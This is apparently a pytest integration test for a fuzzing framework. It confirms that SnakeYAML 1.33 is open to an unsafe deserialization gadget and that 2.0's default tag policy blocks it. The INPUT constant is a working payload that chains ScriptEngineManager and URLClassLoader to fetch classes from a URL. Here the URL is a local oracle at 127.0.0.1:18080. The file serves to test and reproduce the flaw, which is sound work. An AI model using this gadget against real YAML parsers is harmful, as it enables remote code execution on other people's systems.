"""Unchanged SnakeYAML deserialization and its fixed default tag policy."""
import hashlib
import json
import os
import time
from pathlib import Path

import pytest

from fbv3 import replay
from fbv3.bundles import export_bundle, verify_bundle
from fbv3.config import JvmConfig, Task
from fbv3.jvm.evidence import save
from fbv3.jvm.runner import run
from fbv3.reproduction_oracle import configure
from fbv3.sandbox import docker
from fbv3.source import git_metadata
from fbv3.triage import prepare_reproducer_bundle, run_reproducer, write_reproducer_sources

pytestmark = pytest.mark.docker
COMMITS = ("7f5106920d7754ecab734725ba577083e55c7204", "59ddbb3304bb8e22e2004d74cddaf9ed4086632e")
REQUEST_PATH = "/fbv3-snakeyaml/META-INF/services/javax.script.ScriptEngineFactory"
INPUT = ("!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader "
         "[[!!java.net.URL [\"http://127.0.0.1:18080/fbv3-snakeyaml/\"]]]]\n").encode()


def recipe():
    return {"build_sh": '''mkdir -p "$OUT/project" "$OUT/harness"
find "$SRC/src/main/java" -name '*.java' -print > "$OUT/sources.list"
javac --release 8 -g -d "$OUT/project" @"$OUT/sources.list"
javac --release 8 -g -cp "$OUT/project" -d "$OUT/harness" "$HARNESS/fuzz/YamlFuzzer.java"''',
        "target_class": "fuzz.YamlFuzzer", "harness_path": "fuzz/YamlFuzzer.java",
        "harness_code": '''package fuzz;
import java.nio.charset.StandardCharsets;
import org.yaml.snakeyaml.Yaml;
public final class YamlFuzzer {
 public static void fuzzerTestOneInput(byte[] data) {
  new Yaml().load(new String(data,StandardCharsets.UTF_8));
 }
}''', "class_path": ["project", "harness"], "project_classes": ["project"],
        "instrumentation_includes": ["org.yaml.snakeyaml.**"]}


def test_real_snakeyaml_deserialization_requests_service_and_fixed_default_blocks_it(tmp_path):
    locations = [os.environ.get(key) for key in ("FBV3_TEST_SNAKEYAML_SOURCE", "FBV3_TEST_SNAKEYAML_FIXED_SOURCE")]
    image = JvmConfig().image
    if not all(locations) or not docker.image_exists(image):
        pytest.skip("set unchanged SnakeYAML 1.33 and 2.0 checkouts")
    sources = [Path(location).resolve() for location in locations]
    for source, commit in zip(sources, COMMITS):
        metadata = git_metadata(source)
        assert metadata["source_commit"] == commit and not metadata["source_dirty"]
    seeds = tmp_path / "seeds"
    seeds.mkdir()
    trigger = seeds / "script-engine-loader"
    trigger.write_bytes(INPUT)
    (seeds / "ordinary").write_bytes(b"message: hello\n")
    build = tmp_path / "recipe.json"
    save(build, recipe())
    sha = hashlib.sha256(INPUT).hexdigest()
    for source, version in zip(sources, ("1.33", "2.0")):
        root = tmp_path / version
        task = Task.from_dict({"name": "snakeyaml-" + version, "project": "snakeyaml", "language": "jvm",
            "source_dir": str(source), "output": str(root), "resource_profile": "small", "agents": {"max_sessions": 1},
            "stages": ["integrate", "directed"],
            "integrate": {"max_rounds": 1, "build_memory_mb": 1024, "build_cpus": 1},
            "jvm": {"image": image, "initial_build": str(build), "max_crashes": 2},
            "harness": {"review": False}, "directed": {"mode": "baseline", "duration_seconds": 1,
                "corpus_dirs": [str(seeds)], "fuzzer_memory_mb": 1024, "fuzzer_cpus": 1, "rss_limit_mb": 512},
            "triage": {"enabled": False, "replay_attempts": 2}})
        result = run(task, deadline=time.monotonic() + 480)
        assert result["status"] == "completed", result.get("end_reason")
        measured = json.loads((root / "results/jvm.json").read_text())
        assert measured["after"]["counters"]["METHOD"]["covered"] > 0
        matching = [row for row in measured["findings"] if row["input_sha256"] == sha
                    and row["fault"]["class"] == "com.code_intelligence.jazzer.api.FuzzerSecurityIssueMedium"]
        assert bool(matching) == (version == "1.33")
        if matching:
            assert matching[0]["stable_replay"]
            fid = "jvm-" + matching[0]["fault"]["signature_short"]
        assert verify_bundle(export_bundle(root, tmp_path / ("snakeyaml-" + version + ".tar.gz")))["ok"]
    finding = tmp_path / "1.33/results/findings" / fid
    expected = replay.saved_fault(finding)
    app = finding / "reproducer"
    write_reproducer_sources(app, '''mkdir -p "$FBV3_OUTPUT/classes"
find "$FBV3_SOURCE/src/main/java" -name '*.java' -print > "$FBV3_OUTPUT/sources.list"
javac --release 8 -g -d "$FBV3_OUTPUT/classes" @"$FBV3_OUTPUT/sources.list"
javac --release 8 -g -cp "$FBV3_OUTPUT/classes" -d "$FBV3_OUTPUT/classes" "$FBV3_BUNDLE/App.java"''',
        '''exec java -Xmx256m -cp "$FBV3_OUTPUT/classes" App "$FBV3_INPUT"''',
        {"App.java": '''import java.nio.file.*;
import java.nio.charset.StandardCharsets;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.error.YAMLException;
public final class App {
 public static void main(String[] args) throws Exception {
  try { new Yaml().load(new String(Files.readAllBytes(Paths.get(args[0])),StandardCharsets.UTF_8)); }
  catch (YAMLException rejected) { System.err.println(rejected.getClass().getName()); }
 }
}'''})
    configure(app, trigger, expected, {"kind": "http_request", "port": 18080, "method": "GET", "path": REQUEST_PATH})
    assert prepare_reproducer_bundle(app, trigger)
    runtime = json.loads((tmp_path / "1.33/lg/jvm/jvm-runtime.json").read_text())
    for source, version in zip(sources, ("1.33", "2.0")):
        for attempt in range(2):
            result = run_reproducer(image=runtime["image"], source=source, artifact=trigger, bundle=app,
                out=tmp_path / f"ordinary-{version}-{attempt}", expected=expected,
                timeout_s=90, memory_mb=1024, cpus=1)
            assert result["phase"] == "run" and not result["incomplete_reason"]
            assert result["matched"] == (version == "1.33")
            assert result["production_oracle"]["matched"] == result["matched"]
            assert result["exit_code"] == 0 and not result["crash_class"]
    portable = export_bundle(tmp_path / "1.33", tmp_path / "snakeyaml-production.tar.gz")
    assert verify_bundle(portable)["ok"]
    exported = replay.replay_report(portable, finding_id=fid, timeout_s=90, output=tmp_path / "exported-production")
    assert exported["matched"] and exported["exit_code"] == 0
    assert exported["production_oracle"]["matched"]
